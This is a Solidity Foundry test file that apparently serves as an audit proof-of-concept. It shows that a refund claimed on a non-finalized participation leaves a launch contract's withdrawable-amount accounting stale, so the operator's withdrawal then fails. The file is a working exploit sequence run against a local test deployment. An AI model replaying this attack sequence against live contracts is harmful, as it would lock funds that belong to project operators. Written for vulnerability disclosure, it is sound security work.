// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_455_L00b1_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupLaunchGroup();

        bytes32 pid1 = "p1";
        bytes32 pid2 = "p2";
        _participate(pid1, bytes32(uint256(1)), user1, 1000 * 10 ** launch.tokenDecimals());
        _participate(pid2, bytes32(uint256(2)), user2, 500 * 10 ** launch.tokenDecimals());

        // Finalize only pid1 (winner). pid2 stays non-finalized so it can be refunded.
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = pid1;
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        _victim(testWithdrawalAddress);
        _attacker(user2);
        _protocol(address(launch));
        _measureToken(address(currency));

        // Before attack: legitimate small withdraw must succeed.
        vm.prank(testWithdrawalAddress);
        (bool okBefore,) = _probe(
            "withdraw",
            address(launch),
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), 1)
        );
        assertTrue(okBefore, "before withdraw failed");

        // Attack: user2 claims refund on non-finalized pid2 (reduces contract balance).
        _claimRefund(pid2, bytes32(uint256(2)), user2);

        // After attack: withdraw the full stale withdrawable amount.
        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        vm.prank(testWithdrawalAddress);
        (bool okAfter,) = _probe(
            "withdraw",
            address(launch),
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), withdrawable)
        );
        assertFalse(okAfter, "withdraw should have failed due to stale accounting");
    }

    function _participate(bytes32 pid, bytes32 uid, address user, uint256 amount) private {
        ParticipationRequest memory r = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: pid,
            userId: uid,
            userAddress: user,
            tokenAmount: amount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.startPrank(user);
        currency.approve(address(launch), _getCurrencyAmount(testLaunchGroupId, address(currency), amount));
        launch.participate(r, sig);
        vm.stopPrank();
    }

    function _claimRefund(bytes32 pid, bytes32 uid, address user) private {
        ClaimRefundRequest memory r = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: pid,
            userId: uid,
            userAddress: user,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.prank(user);
        launch.claimRefund(r, sig);
    }
}
